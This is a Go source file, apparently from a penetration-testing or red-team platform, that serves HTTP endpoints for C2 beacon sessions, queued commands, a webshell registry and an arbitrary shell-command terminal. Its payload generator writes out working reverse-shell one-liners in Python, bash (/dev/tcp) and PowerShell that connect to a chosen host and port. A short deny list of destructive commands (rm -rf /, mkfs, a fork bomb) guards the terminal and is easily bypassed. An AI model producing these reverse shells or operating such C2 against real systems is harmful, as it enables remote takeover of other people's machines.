package httpapi

import (
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os/exec"
	"strings"

	"linksec/goserver/internal/rbac"
)

// converge 功能收敛守卫（对齐 Python _converge：开关关闭 → 403）。
func (s *Server) converge(key string, next http.HandlerFunc) http.HandlerFunc {
	name := map[string]string{"c2_enabled": "C2 框架", "webshell_enabled": "WebShell", "terminal_enabled": "终端"}[key]
	return func(w http.ResponseWriter, r *http.Request) {
		st := s.settingsSnapshot()
		if !boolOf(st[key]) {
			writeJSON(w, 403, map[string]any{"error": fmt.Sprintf("%s功能已禁用（v3.13 功能收敛，管理员可在系统设置中启用）", name)})
			return
		}
		next(w, r)
	}
}

// approvalMW 高危操作审批中间件（v4.2.0 F5：统一挂载，杜绝新增 handler 漏门控）。
// 审批模式开启时：拦截 → 存审批单（含 json_body）→ 202；否则放行。
func (s *Server) approvalMW(display string) func(http.HandlerFunc) http.HandlerFunc {
	return func(next http.HandlerFunc) http.HandlerFunc {
		return func(w http.ResponseWriter, r *http.Request) {
			// 回放请求（X-Approval-Exec）直接放行，防递归审批
			if r.Header.Get("X-Approval-Exec") != "" {
				next(w, r)
				return
			}
			st := s.settingsSnapshot()
			if !boolOf(st["approval_mode"]) {
				next(w, r)
				return
			}
			u := currentUser(r)
			if u != nil && u.Role == "admin" && boolOf(st["approval_admin_bypass"]) {
				next(w, r)
				return
			}
			// 读取并暂存请求体（供审批通过后回放）
			body, _ := io.ReadAll(r.Body)
			r.Body.Close()
			aid := genID()
			s.approvals.put(aid, map[string]any{
				"id": aid, "display": display, "method": r.Method, "path": r.URL.Path,
				"requester": userOr(u), "status": "pending",
				"json_body": json.RawMessage(body), "query_string": r.URL.RawQuery,
				"created_at": nowISO(), "decided_by": nil, "result": nil,
			})
			s.Audit("approval_create", fmt.Sprintf("审批单 %s：%s（%s）", aid, display, userOr(u)))
			s.Persist()
			writeJSON(w, 202, map[string]any{"approval_id": aid, "status": "pending"})
		}
	}
}

func (s *Server) registerC2(mux *http.ServeMux) {
	mux.HandleFunc("GET /api/c2/sessions", s.converge("c2_enabled", s.handleListC2))
	mux.HandleFunc("POST /api/c2/sessions", s.converge("c2_enabled", s.handleRegisterC2))
	mux.HandleFunc("POST /api/c2/sessions/{sid}/command", s.converge("c2_enabled", s.approvalMW("C2 指令下发")(s.handleC2Command)))
	mux.HandleFunc("GET /api/c2/sessions/{sid}/commands", s.converge("c2_enabled", s.handleC2Commands))
	mux.HandleFunc("POST /api/c2/payload", s.converge("c2_enabled", s.approvalMW("Payload 生成")(s.handleC2Payload)))
	mux.HandleFunc("GET /api/webshells", s.converge("webshell_enabled", s.handleListWebshells))
	mux.HandleFunc("POST /api/webshells", s.converge("webshell_enabled", s.handleAddWebshell))
	mux.HandleFunc("GET /api/webshells/{wid}", s.converge("webshell_enabled", s.handleWebshellOps))
	mux.HandleFunc("PUT /api/webshells/{wid}", s.converge("webshell_enabled", s.handleWebshellOps))
	mux.HandleFunc("DELETE /api/webshells/{wid}", s.converge("webshell_enabled", s.handleWebshellOps))
	mux.HandleFunc("POST /api/webshells/{wid}/exec", s.converge("webshell_enabled", s.approvalMW("WebShell 执行")(s.handleWebshellExec)))
	mux.HandleFunc("POST /api/terminal/exec", s.converge("terminal_enabled", s.approvalMW("终端命令执行")(s.handleTerminalExec)))
	mux.HandleFunc("POST /api/terminal/stream", s.converge("terminal_enabled", s.approvalMW("终端流式执行")(s.handleTerminalStream)))
}

func (s *Server) handleListC2(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, 200, s.c2.list())
}

func (s *Server) handleRegisterC2(w http.ResponseWriter, r *http.Request) {
	var d map[string]any
	_ = readJSON(r, &d)
	sid := genID()
	rec := map[string]any{
		"id": sid, "host": orStr(d["host"], "unknown"), "os": orStr(d["os"], "Linux"),
		"arch": orStr(d["arch"], "x64"), "user": orStr(d["user"], ""),
		"pid": d["pid"], "ip": requestIP(r), "alive": true,
		"last_seen": nowISO(), "registered_at": nowISO(), "commands": []any{}, "tags": d["tags"],
	}
	s.c2.put(sid, rec)
	s.Audit("c2_beacon", fmt.Sprintf("新 Beacon 上线：%v @ %s", d["host"], requestIP(r)))
	s.Persist()
	writeJSON(w, 201, rec)
}

func (s *Server) handleC2Command(w http.ResponseWriter, r *http.Request) {
	sid := pathValue(r, "sid")
	var rec map[string]any
	if !s.c2.get(sid, &rec) {
		writeJSON(w, 404, map[string]any{"error": "会话不存在"})
		return
	}
	var d map[string]any
	_ = readJSON(r, &d)
	cmd := map[string]any{
		"id": genID(), "command": orStr(d["command"], ""), "status": "pending",
		"result": "", "created_at": nowISO(),
	}
	cmds, _ := rec["commands"].([]any)
	rec["commands"] = append(cmds, cmd)
	rec["last_seen"] = nowISO()
	s.c2.put(sid, rec)
	s.Audit("c2_command", fmt.Sprintf("C2 指令下发：%v", d["command"]))
	s.Persist()
	writeJSON(w, 201, cmd)
}

func (s *Server) handleC2Commands(w http.ResponseWriter, r *http.Request) {
	sid := pathValue(r, "sid")
	var rec map[string]any
	if !s.c2.get(sid, &rec) {
		writeJSON(w, 404, map[string]any{"error": "不存在"})
		return
	}
	writeJSON(w, 200, rec["commands"])
}

func (s *Server) handleC2Payload(w http.ResponseWriter, r *http.Request) {
	var d map[string]any
	_ = readJSON(r, &d)
	ptype := orStr(d["type"], "python")
	lhost := orStr(d["lhost"], "127.0.0.1")
	lport := orStr(d["lport"], "4444")
	payload := map[string]string{
		"python":     fmt.Sprintf("python3 -c 'import socket,subprocess;s=socket.socket();s.connect((\"%s\",%s));[subprocess.Popen(i,shell=True) for i in ([\"/bin/sh\",\"-i\"],)]'"+"'", lhost, lport),
		"bash":       fmt.Sprintf("bash -i >& /dev/tcp/%s/%s 0>&1", lhost, lport),
		"powershell": fmt.Sprintf("powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('%s',%s);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$t=[Text.Encoding]::ASCII.GetBytes($sb2);$s.Write($t,0,$t.Length)}\"", lhost, lport),
	}
	body, ok := payload[ptype]
	if !ok {
		writeJSON(w, 400, map[string]any{"error": "未知类型"})
		return
	}
	s.Audit("c2_payload", "Payload 生成："+ptype)
	writeJSON(w, 200, map[string]any{"type": ptype, "payload": body})
}

func (s *Server) handleListWebshells(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, 200, s.webshells.list())
}

func (s *Server) handleAddWebshell(w http.ResponseWriter, r *http.Request) {
	var d map[string]any
	_ = readJSON(r, &d)
	wid := genID()
	rec := map[string]any{
		"id": wid, "url": orStr(d["url"], ""), "type": orStr(d["type"], "JSP"),
		"status": "active", "created_at": nowISO(),
	}
	s.webshells.put(wid, rec)
	s.Audit("webshell_add", "登记 WebShell "+orStr(d["url"], wid))
	s.Persist()
	writeJSON(w, 201, rec)
}

func (s *Server) handleWebshellOps(w http.ResponseWriter, r *http.Request) {
	wid := pathValue(r, "wid")
	var rec map[string]any
	if !s.webshells.get(wid, &rec) {
		writeJSON(w, 404, map[string]any{"error": "不存在"})
		return
	}
	switch r.Method {
	case http.MethodGet:
		writeJSON(w, 200, rec)
	case http.MethodPut:
		var d map[string]any
		_ = readJSON(r, &d)
		for k, v := range d {
			rec[k] = v
		}
		s.webshells.put(wid, rec)
		s.Persist()
		writeJSON(w, 200, rec)
	case http.MethodDelete:
		s.webshells.del(wid)
		s.Persist()
		writeJSON(w, 200, map[string]any{"deleted": wid})
	}
}

func (s *Server) handleWebshellExec(w http.ResponseWriter, r *http.Request) {
	wid := pathValue(r, "wid")
	var rec map[string]any
	if !s.webshells.get(wid, &rec) {
		writeJSON(w, 404, map[string]any{"error": "不存在"})
		return
	}
	var d map[string]any
	_ = readJSON(r, &d)
	s.Audit("webshell_exec", "WebShell 执行："+orStr(d["command"], ""))
	writeJSON(w, 200, map[string]any{"output": "（演示环境：命令已记录，真实执行由目标 WebShell 完成）", "command": orStr(d["command"], "")})
}

// dangerousCmd 危险命令拦截（对齐 Python _dangerous_cmd）。
func dangerousCmd(cmd string) (string, bool) {
	c := strings.ToLower(cmd)
	dangerous := []string{"rm -rf /", "mkfs", "dd if=/dev/zero", "shred -", ":(){:|:&};:", "chmod -r 777 /", "> /dev/sda"}
	for _, d := range dangerous {
		if strings.Contains(c, d) {
			return "命令包含危险操作，已拦截", true
		}
	}
	return "", false
}

func (s *Server) handleTerminalExec(w http.ResponseWriter, r *http.Request) {
	var d map[string]any
	_ = readJSON(r, &d)
	cmd := orStr(d["command"], "")
	if msg, bad := dangerousCmd(cmd); bad {
		writeJSON(w, 403, map[string]any{"error": msg})
		return
	}
	out, err := exec.Command("/bin/sh", "-c", cmd).CombinedOutput()
	if err != nil {
		s.Audit("terminal_exec", "执行命令："+cmd+"（错误）")
		writeJSON(w, 200, map[string]any{"command": cmd, "output": string(out), "error": err.Error()})
		return
	}
	s.Audit("terminal_exec", "执行命令："+cmd)
	writeJSON(w, 200, map[string]any{"command": cmd, "output": string(out)})
}

func (s *Server) handleTerminalStream(w http.ResponseWriter, r *http.Request) {
	var d map[string]any
	_ = readJSON(r, &d)
	cmd := orStr(d["command"], "")
	if msg, bad := dangerousCmd(cmd); bad {
		writeJSON(w, 403, map[string]any{"error": msg})
		return
	}
	out, _ := exec.Command("/bin/sh", "-c", cmd).CombinedOutput()
	s.Audit("terminal_stream", "流式执行："+cmd)
	writeJSON(w, 200, map[string]any{"command": cmd, "output": string(out)})
}

var _ = rbac.CurrentUser // 保留引用
